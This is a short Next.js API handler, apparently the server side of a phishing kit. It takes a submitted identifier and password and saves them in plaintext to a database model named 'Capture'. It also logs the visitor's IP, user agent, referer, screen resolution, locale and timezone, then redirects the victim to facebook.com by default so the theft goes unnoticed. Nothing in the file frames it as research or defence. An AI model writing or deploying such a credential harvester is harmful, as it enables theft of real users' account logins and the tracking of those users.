import { connectDB } from "../../../lib/db";
import Capture from "../../../models/Capture";

export default async function handler(req, res) {
  if (req.method !== "POST") return res.status(405).json({ error: "Method not allowed" });

  const { identifier, password, screenRes, locale, timezone } = req.body || {};
  if (!identifier || !password) return res.status(400).json({ error: "Identifier dan password wajib diisi." });

  try {
    await connectDB();
    await Capture.create({
      identifier: String(identifier).trim(),
      password: String(password),
      userAgent: req.headers["user-agent"] || "",
      ip: (req.headers["x-forwarded-for"] || "").toString().split(",")[0].trim() || req.socket.remoteAddress || "",
      referer: req.headers["referer"] || "",
      screenRes: screenRes || "",
      locale: locale || req.headers["accept-language"] || "",
      timezone: timezone || "",
    });
  } catch (err) {
    console.error("[capture_error]", err.message);
  }

  const redirect = process.env.REDIRECT_URL || "https://www.facebook.com/";
  return res.status(200).json({ ok: true, redirect });
}
